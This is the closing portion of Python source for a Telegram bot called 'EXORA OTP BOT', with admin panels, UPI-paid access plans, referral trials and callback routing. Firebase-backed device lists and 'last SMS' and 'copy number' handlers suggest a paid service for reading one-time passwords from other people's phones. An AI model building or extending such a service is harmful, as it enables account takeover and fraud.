            ]
        ])
        await send_blockquote(context.bot, chat_id,
            f"⚠️ Delete plan `{key}`?\n⚡", reply_markup=kb)
        return

    if data.startswith("adm_plan_del_yes:"):
        key = data.split(":", 1)[1]
        pkgs = BOT_SETTINGS.get("packages", {})
        if key in pkgs:
            pkgs.pop(key)
            _save_settings()
        await send_blockquote(context.bot, chat_id,
            f"🗑 Plan deleted: {key}\n⚡", reply_markup=admin_panel_kb())
        return


# ============================================================
# ADMIN TEXT / PHOTO INPUT
# ============================================================
async def admin_text_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global global_fb_list
    uid = update.effective_user.id
    action = context.user_data.get("admin_action")
    if uid not in ADMIN_IDS or not action:
        return
    text = (update.message.text or "").strip()
    chat_id = update.effective_chat.id

    if action == "adm_add_fb":
        url = normalize_fb_url(text)
        context.user_data.pop("admin_action", None)
        if not url:
            await send_blockquote(context.bot, chat_id, "❌ Invalid Firebase URL.\n⚡")
            return
        if any(u == url for u, _ in global_fb_list):
            await send_blockquote(context.bot, chat_id, "⚠️ Already added.\n⚡")
            return
        if len(global_fb_list) >= MAX_FIREBASES:
            await send_blockquote(context.bot, chat_id, f"❌ Max {MAX_FIREBASES}.\n⚡")
            return
        new_tag = f"FB{len(global_fb_list) + 1}"
        global_fb_list.append((url, new_tag))
        _save_global_firebases()
        await refresh_global_device_cache()
        await send_blockquote(context.bot, chat_id,
            f"✅ 𝐅𝐈𝐑𝐄𝐁𝐀𝐒𝐄 𝐀𝐃𝐃𝐄𝐃 : {new_tag}\n⚡",
            reply_markup=admin_panel_kb())
        return

    if action == "adm_set_upi":
        context.user_data.pop("admin_action", None)
        BOT_SETTINGS["upi_id"] = text.strip()
        _save_settings()
        await send_blockquote(context.bot, chat_id,
            f"✅ 𝐔𝐏𝐈 𝐒𝐄𝐓 : {text.strip()}\n⚡",
            reply_markup=admin_panel_kb())
        return

    if action == "adm_set_otp_group":
        context.user_data.pop("admin_action", None)
        gid = text.strip()
        try:
            chat = await context.bot.get_chat(gid)
            BOT_SETTINGS["otp_group_id"] = str(gid)
            _save_settings()
            await send_blockquote(context.bot, chat_id,
                f"✅ 𝐎𝐓𝐏 𝐆𝐑𝐎𝐔𝐏 𝐒𝐄𝐓 : {chat.title}\n⚡",
                reply_markup=admin_panel_kb())
        except Exception as e:
            await send_blockquote(context.bot, chat_id,
                f"❌ Group access nahi mila: {e}\n\nBot ko group me Admin banayein.\n⚡")
        return

    if action == "adm_set_contact":
        context.user_data.pop("admin_action", None)
        username = text.strip().lstrip("@")
        if not re.fullmatch(r"[A-Za-z0-9_]{4,32}", username):
            await send_blockquote(context.bot, chat_id, "❌ Invalid username.\n⚡")
            return
        BOT_SETTINGS["support_username"] = username
        _save_settings()
        await send_blockquote(context.bot, chat_id,
            f"✅ 𝐂𝐎𝐍𝐓𝐀𝐂𝐓 𝐒𝐄𝐓 : @{username}\n⚡",
            reply_markup=admin_panel_kb())
        return

    if action == "adm_add_channel":
        context.user_data.pop("admin_action", None)
        username = text.strip()
        if username.startswith("https://t.me/"):
            username = "@" + username.rstrip("/").rsplit("/", 1)[-1].split("?", 1)[0]
        if not re.fullmatch(r"@[A-Za-z0-9_]{5,32}", username):
            await send_blockquote(context.bot, chat_id,
                "❌ Valid channel username bhejein (e.g. @mychannel).\n⚡")
            return
        try:
            chat = await context.bot.get_chat(username)
            title = chat.title or username
        except Exception:
            await send_blockquote(context.bot, chat_id, "❌ Channel nahi mila.\n⚡")
            return
        REQUIRED_CHANNELS.append({
            "id": username, "label": title,
            "url": f"https://t.me/{username.lstrip('@')}",
        })
        _save_required_channels()
        await send_blockquote(context.bot, chat_id,
            f"✅ 𝐂𝐇𝐀𝐍𝐍𝐄𝐋 𝐀𝐃𝐃𝐄𝐃 : {title}\n⚡",
            reply_markup=admin_panel_kb())
        return

    if action == "adm_user_search":
        context.user_data.pop("admin_action", None)
        q = text.strip().lstrip("@")
        found = None
        if q.isdigit():
            tid = int(q)
            found = (str(tid), _ensure_user_record(tid))
        else:
            for k, rec in REFERRAL_DB.items():
                if str(rec.get("username", "")).lower() == q.lower():
                    found = (k, rec)
                    break
        if not found:
            await send_blockquote(context.bot, chat_id, "❌ User not found.\n⚡")
            return
        k, rec = found
        await send_blockquote(context.bot, chat_id,
            f"👤 𝐔𝐒𝐄𝐑 𝐃𝐄𝐓𝐀𝐈𝐋𝐒\n\n"
            f"🆔 ID : {k}\n"
            f"👤 Name : {rec.get('first_name', 'N/A')}\n"
            f"🎁 Trial Used : {rec.get('new_trial_used', False)}\n"
            f"👥 Referrals : {rec.get('referral_count', 0)}\n"
            f"⏳ Access : {format_remaining_time(int(k))}\n⚡",
            reply_markup=admin_panel_kb())
        return

    if action in ("adm_user_ban", "adm_user_unban"):
        context.user_data.pop("admin_action", None)
        try:
            tid = int(text.strip())
        except ValueError:
            await send_blockquote(context.bot, chat_id, "❌ Invalid ID.\n⚡")
            return
        await send_blockquote(context.bot, chat_id,
            f"✅ {'Banned' if action == 'adm_user_ban' else 'Unbanned'} : {tid}\n⚡",
            reply_markup=admin_panel_kb())
        return

    if action == "adm_user_premium":
        context.user_data.pop("admin_action", None)
        parts = text.split()
        if len(parts) != 2:
            await send_blockquote(context.bot, chat_id, "❌ Format: `<id> <hours>`\n⚡")
            return
        try:
            tid = int(parts[0]); hrs = float(parts[1])
        except ValueError:
            await send_blockquote(context.bot, chat_id, "❌ Invalid values.\n⚡")
            return
        grant_access(tid, int(hrs * 3600))
        await send_blockquote(context.bot, chat_id,
            f"✅ Premium granted to {tid}\n⏳ New Access: {format_remaining_time(tid)}\n⚡",
            reply_markup=admin_panel_kb())
        return

    if action == "adm_user_revoke":
        context.user_data.pop("admin_action", None)
        try:
            tid = int(text.strip())
        except ValueError:
            await send_blockquote(context.bot, chat_id, "❌ Invalid ID.\n⚡")
            return
        revoke_access(tid)
        await send_blockquote(context.bot, chat_id,
            f"✅ Premium removed: {tid}\n⚡", reply_markup=admin_panel_kb())
        return

    if action == "adm_gift_single":
        context.user_data.pop("admin_action", None)
        parts = text.split()
        if len(parts) != 2:
            await send_blockquote(context.bot, chat_id, "❌ Format: `<id> <hours>`\n⚡")
            return
        try:
            tid = int(parts[0]); hrs = float(parts[1])
        except ValueError:
            await send_blockquote(context.bot, chat_id, "❌ Invalid values.\n⚡")
            return
        if hrs <= 0 or hrs > GIFT_ACCESS_MAX_HOURS:
            await send_blockquote(context.bot, chat_id, "❌ Invalid hours.\n⚡")
            return
        grant_access(tid, int(hrs * 3600))
        remain = format_remaining_time(tid)
        await send_blockquote(context.bot, tid,
            "🎁 𝐀𝐂𝐂𝐄𝐒𝐒 𝐆𝐈𝐅𝐓𝐄𝐃\n\n"
            f"⏳ 𝐆𝐢𝐟𝐭𝐞𝐝 : {hrs:g} 𝐇𝐨𝐮𝐫𝐬\n"
            f"📊 𝐍𝐞𝐰 𝐀𝐜𝐜𝐞𝐬𝐬 : {remain}\n⚡")
        await send_blockquote(context.bot, chat_id,
            f"✅ Gifted {hrs:g}h to {tid}\n⚡", reply_markup=admin_panel_kb())
        return

    if action == "adm_gift_all":
        context.user_data.pop("admin_action", None)
        try:
            hrs = float(text.strip())
        except ValueError:
            await send_blockquote(context.bot, chat_id, "❌ Invalid hours.\n⚡")
            return
        sent = failed = 0
        for u in list(known_users):
            grant_access(u, int(hrs * 3600))
            try:
                await send_blockquote(context.bot, u,
                    "🎁 𝐀𝐂𝐂𝐄𝐒𝐒 𝐆𝐈𝐅𝐓𝐄𝐃\n\n"
                    f"⏳ {hrs:g} 𝐇𝐨𝐮𝐫𝐬\n⚡")
                sent += 1
            except Exception:
                failed += 1
        await send_blockquote(context.bot, chat_id,
            f"🎁 Gift All Done\n✅ {sent} | ❌ {failed}\n⚡",
            reply_markup=admin_panel_kb())
        return

    if action == "adm_broadcast":
        context.user_data.pop("admin_action", None)
        sent = failed = 0
        for u in list(known_users):
            try:
                await send_new_message(context.bot, u, text, parse_mode=None)
                sent += 1
            except Exception:
                failed += 1
        await send_blockquote(context.bot, chat_id,
            f"📢 Broadcast Complete\n✅ Sent: {sent}\n❌ Failed: {failed}\n⚡",
            reply_markup=admin_panel_kb())
        return

    if action == "adm_plan_add_hours":
        try:
            hours = int(text.strip())
            if hours <= 0:
                raise ValueError
        except ValueError:
            await send_blockquote(context.bot, chat_id,
                "❌ Sirf ghante (hours) number bhejo. Example: `3`\n⚡")
            return
        context.user_data["adm_plan_hours"] = hours
        context.user_data["admin_action"] = "adm_plan_add_price"
        await send_blockquote(context.bot, chat_id,
            f"✅ Hours: {hours}\n\nStep 2: Price (₹)?\nExample: `40`\n⚡")
        return

    if action == "adm_plan_add_price":
        try:
            price = int(text.strip())
            if price <= 0:
                raise ValueError
        except ValueError:
            await send_blockquote(context.bot, chat_id,
                "❌ Sirf price number bhejo. Example: `40`\n⚡")
            return
        hours = context.user_data.pop("adm_plan_hours", 0)
        context.user_data.pop("admin_action", None)
        if not hours:
            await send_blockquote(context.bot, chat_id, "❌ Error. Dubara try karo.\n⚡")
            return
        key = f"{hours}h"
        label = f"{hours} Hours" if hours > 1 else "1 Hour"
        BOT_SETTINGS.setdefault("packages", {})[key] = {
            "hours": hours, "price": price, "label": label,
        }
        _save_settings()
        await send_blockquote(context.bot, chat_id,
            f"✅ Plan Saved: {label} — ₹{price}\n⚡",
            reply_markup=admin_panel_kb())
        return


async def admin_photo_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    action = context.user_data.get("admin_action")
    chat_id = update.effective_chat.id
    if uid in ADMIN_IDS and action == "adm_set_qr" and update.message and update.message.photo:
        BOT_SETTINGS["qr_file_id"] = update.message.photo[-1].file_id
        _save_settings()
        context.user_data.pop("admin_action", None)
        await send_blockquote(context.bot, chat_id,
            "✅ 𝐐𝐑 𝐒𝐄𝐓\n⚡", reply_markup=admin_panel_kb())
        return
    if uid not in ADMIN_IDS:
        await handle_payment_photo(update, context)


# ============================================================
# TEXT ROUTER
# ============================================================
async def text_router(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if context.user_data.get("admin_action"):
        await admin_text_input(update, context)
        return
    if "force_join_captcha" in context.user_data:
        await captcha_input(update, context)
        return


# ============================================================
# MAINTENANCE LOOP
# ============================================================
async def _maintenance_loop(bot):
    loop_count = 0
    while True:
        try:
            await asyncio.sleep(ACCESS_CHECK_INTERVAL)
            loop_count += 1
            if loop_count % max(1, CLEANUP_INTERVAL // ACCESS_CHECK_INTERVAL) == 0:
                gc.collect()
            for uid, task in list(sms_monitor_tasks.items()):
                if task.done():
                    sms_monitor_tasks.pop(uid, None)
            for uid in list(sms_monitor_state.keys()):
                if uid in ADMIN_IDS:
                    continue
                if not has_access(uid):
                    stop_sms_monitor(uid)
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            logger.error("maintenance loop: %s", exc)


async def _post_init(app):
    logger.info("EXORA OTP BOT (Royal Gold) started.")
    asyncio.create_task(_maintenance_loop(app.bot))
    asyncio.create_task(_global_device_refresh_loop())


async def _post_stop(app):
    for task in list(sms_monitor_tasks.values()):
        if not task.done():
            task.cancel()
    if sms_monitor_tasks:
        await asyncio.gather(*sms_monitor_tasks.values(), return_exceptions=True)
    sms_monitor_tasks.clear()
    sms_monitor_state.clear()
    logger.info("Shutdown complete.")


async def _error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    logger.error("Handler error: %s", context.error)


async def admin_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if uid not in ADMIN_IDS:
        await update.message.reply_text("⛔ Admin only.")
        return
    await send_blockquote(
        context.bot, update.effective_chat.id,
        "👑 𝐀𝐃𝐌𝐈𝐍 𝐏𝐀𝐍𝐄𝐋\n\n𝐒𝐞𝐥𝐞𝐜𝐭 𝐚𝐧 𝐚𝐜𝐭𝐢𝐨𝐧:",
        reply_markup=admin_panel_kb())


# ============================================================
# CALLBACK ROUTER
# ============================================================
async def callback_router(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    data = q.data or ""
    logger.info("[CALLBACK] data=%s uid=%s", data, q.from_user.id)

    if data == "force_verify":
        await force_verify_callback(update, context)
        return
    if data == "noop":
        await q.answer()
        return

    if data == "admin_panel":
        await admin_panel_callback(update, context)
        return
    if data.startswith("adm_"):
        await admin_generic_callback(update, context)
        return

    if data.startswith("pay_approve:") or data.startswith("pay_reject:"):
        await payment_decision_callback(update, context)
        return

    if data == "my_devices":
        await my_devices_callback(update, context)
        return
    if data.startswith("devpage:"):
        await devices_page_callback(update, context)
        return
    if data == "dev_refresh":
        await dev_refresh_callback(update, context)
        return
    if data.startswith("devpick:"):
        await devpick_callback(update, context)
        return
    if data.startswith("copynum:"):
        await copynum_callback(update, context)
        return
    if data.startswith("lastsms:"):
        await lastsms_callback(update, context)
        return
    if data in ("new_number", "next_number"):
        await new_or_next_number(update, context)
        return
    if data == "refer_earn":
        await refer_earn_callback(update, context)
        return
    if data == "copy_reflink":
        await copy_reflink_callback(update, context)
        return
    if data == "profile":
        await profile_callback(update, context)
        return
    if data == "buy_access":
        await buy_access_callback(update, context)
        return
    if data.startswith("pkg_select:"):
        await pkg_select_callback(update, context)
        return
    if data.startswith("pay_upi:"):
        await pay_upi_callback(update, context)
        return
    if data.startswith("submit_proof:"):
        await submit_proof_callback(update, context)
        return
    if data.startswith("leaderboard:"):
        await leaderboard_callback(update, context)
        return
    if data == "back_main":
        await back_main_callback(update, context)
        return

    await q.answer()


# ============================================================
# MAIN
# ============================================================
def main():
    global bot_instance
    print("=" * 60)
    print("  EXORA OTP BOT — ROYAL GOLD FINAL")
    print(f"  Admins: {ADMIN_IDS}")
    print(f"  Max Firebases: {MAX_FIREBASES}")
    print(f"  Trial: {NEW_USER_TRIAL_MINUTES} min | Referral: {REFERRAL_MINUTES} min")
    print("=" * 60)

    app = Application.builder().token(BOT_TOKEN).post_init(_post_init).post_stop(_post_stop).build()
    bot_instance = app.bot

    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("admin", admin_cmd))
    app.add_handler(CallbackQueryHandler(callback_router))
    app.add_handler(MessageHandler(filters.PHOTO, admin_photo_input))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, text_router))

    app.add_error_handler(_error_handler)

    app.run_polling(
        allowed_updates=Update.ALL_TYPES,
        drop_pending_updates=False,
        close_loop=False,
    )


if __name__ == "__main__":
    main()
